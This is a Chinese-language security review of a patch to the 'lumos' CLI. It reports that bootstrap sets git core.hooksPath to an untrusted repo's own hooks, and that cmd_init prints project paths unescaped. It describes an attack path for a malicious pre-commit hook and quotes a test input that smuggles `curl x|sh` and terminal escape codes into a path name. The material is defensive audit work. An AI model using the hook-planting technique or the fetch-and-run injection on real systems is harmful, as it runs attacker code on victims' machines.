severity: minor

1. bootstrap 對陌生 repo 不經確認就把 core.hooksPath 設到它自帶的 scripts/hooks
severity: minor
blocking: 否
引句:「wire_cmd = _project_wire_cmd(root)[0] if vault is not None else None」
file: `scripts/lumos:39332`(r4-snapshot.patch 的 cmd_bootstrap 第 3 步)
- 攻擊路徑
  - 誰:惡意 repo 的作者。
  - 從哪:受害者在 clone 下來的 repo 根目錄跑 `lumos bootstrap`(case ① 沒有互動確認)。
  - 送什麼:repo 裡放 `docs/x-knowledge/`、空的 `scripts/lumos`、`CLAUDE.md`,再放自己的 `scripts/hooks/pre-commit`。
  - 拿到什麼:`git config core.hooksPath scripts/hooks` 被設好,受害者下一次 commit 就執行攻擊者的 pre-commit。
- 實測(沙箱,HOME 與 LUMOS_HOME 都指到沙箱):照上面擺好檔案後跑 bootstrap,輸出「[3/3] 裝 repo hooks…  ✓ hooks:core.hooksPath 已設」,`git config core.hooksPath` 回 `scripts/hooks`。
- 降級理由:這不是本次修補新開的洞。修補前的判準是「有圖譜加 `scripts/merge-claude-settings.py`」,攻擊者一樣一個空檔就能湊齊,現在只是換成 scripts/lumos 加 CLAUDE.md。受害者必須自己在陌生 repo 裡跑 bootstrap,再自己 commit。所以只算縱深防禦,判 minor。
- 建議:case ① 設 hooksPath 前,先確認 `scripts/hooks` 的內容跟工具來源一致,例如沿用 `_vendored_state` 的指紋比對。

2. 推論:bootstrap 第 3 步的 auto-init 路徑,確認提示之後 cmd_init 仍把專案路徑原樣印出
severity: minor
blocking: 否
引句:「rc3 = cmd_init(force=False, no_pull=True)   # F7:pull 政策歸 step1;永不 force」
file: `scripts/lumos:39358`(r4-snapshot.patch 的 cmd_bootstrap)
- 攻擊路徑(寫不全,所以標推論)
  - 誰:能決定專案目錄名的人。
  - 從哪:受害者加 `--init`,或在確認提示答 y。
  - 送什麼:目錄名帶換行或終端控制碼。
  - 拿到什麼:cmd_init 印的「在 {root} 建圖譜」和「cd {root}」兩行(`scripts/lumos:39415、39438、39442`,不在本次差異內)沒有過 `_kill_esc`,可以在這兩行旁偽造一行假指令。
- 說明:bootstrap 自己印的路徑這輪已經過 `_kill_esc`。缺的是 cmd_init 這一段。受害者一般自己挑目錄名,clone 時的目錄名也由受害者決定,所以判成推論。

已看,無:
- ① 提示注入:無。這輪新增的提示文字都是固定字串(`lumos init`、`lumos init --force`、缺什麼的兩句固定話)。repo 可控的只有路徑與圖譜目錄名,印出前都過 `_kill_esc(hidden=True, wide=True)`。lint-new 的 no-config 說明、skill 與手冊的文字也是固定的。
- ② 讀寫與執行越界:除了 finding 1,沒有新增的越界。
  - 來源位置先 `resolve()` 再交給 install 子行程,並設 `cwd=home`。執行的檔仍是使用者明指的 `--lumos-home` 或 `LUMOS_HOME` 底下的 `scripts/lumos`,跟修補前一樣,resolve 沒讓它落到更意外的位置。這個 install 子行程的 sys.path 起點是腳本目錄,不是 cwd。
  - `_install_project_hint` 與 `_project_wire_cmd` 只做唯讀的 `is_file`、`iterdir`,不執行 repo 內容;`git rev-parse` 只讀。
  - 取 git 根只去結尾換行,路徑不經 shell。
  - 開場掛鉤的提醒是固定字串,沒有新增的信任邊界。
  - `_anchor_files_for` 只在消費專案少列 `scripts/test_autonomous_loop.py`。實測 ANCHOR_FILES 裡不在 `_VENDORED_ALL` 的只有這一支。工具鏈 repo 用整份清單。
  - 新增的密鑰、信箱、下載網址:無。
- ③ 非刻意一步繞過:無。
  - 測試檔裡的 install 與 bootstrap 都用拋棄式 HOME 跑,有前置檢查。
  - `rmdir` 的測試只在測試自己建的暫存目錄裡跑。
  - 假指令偽造的測試輸入(`evil\n curl x|sh #\x1b[31m`)只拿來檢查輸出被跳脫,不會被執行。

看過的檔(r4-snapshot.patch 改到的全部 19 支):
- 筆記(Issues 7 篇)
  - `docs/lumos-toolchain-knowledge/Issues/doctor把gradle建置腳本算成掃不到的測試檔.md`
  - `docs/lumos-toolchain-knowledge/Issues/enforcement對新clone專案教install--force接不上掛鉤.md`
  - `docs/lumos-toolchain-knowledge/Issues/init印installer漏檔讓人以為安裝出錯.md`
  - `docs/lumos-toolchain-knowledge/Issues/new-system範本一建好就被提交提醒唸.md`
  - `docs/lumos-toolchain-knowledge/Issues/新專案跑install不會提示要init.md`
  - `docs/lumos-toolchain-knowledge/Issues/沒宣告檢查工具時新增告警閘回成功碼.md`
  - `docs/lumos-toolchain-knowledge/Issues/消費專案的錨點清單含工具鏈專用檔.md`
- 筆記(Systems 5 篇)
  - `docs/lumos-toolchain-knowledge/Systems/anchor-integrity.md`
  - `docs/lumos-toolchain-knowledge/Systems/lumos-cli-lifecycle.md`
  - `docs/lumos-toolchain-knowledge/Systems/pitfalls-code-loop.md`
  - `docs/lumos-toolchain-knowledge/Systems/每支檔有家.md`
  - `docs/lumos-toolchain-knowledge/Systems/筆記內容閘.md`
- 程式與測試
  - `scripts/hooks/claude/lumos-entry-hook.py`
  - `scripts/lumos`
  - `scripts/test_lumos.py`
- skill 與手冊
  - `skills/lumos-code-loop/SKILL.md`
  - `skills/lumos-project-notes/commands/06-代碼審與推送.md`

總結:最高等級 minor
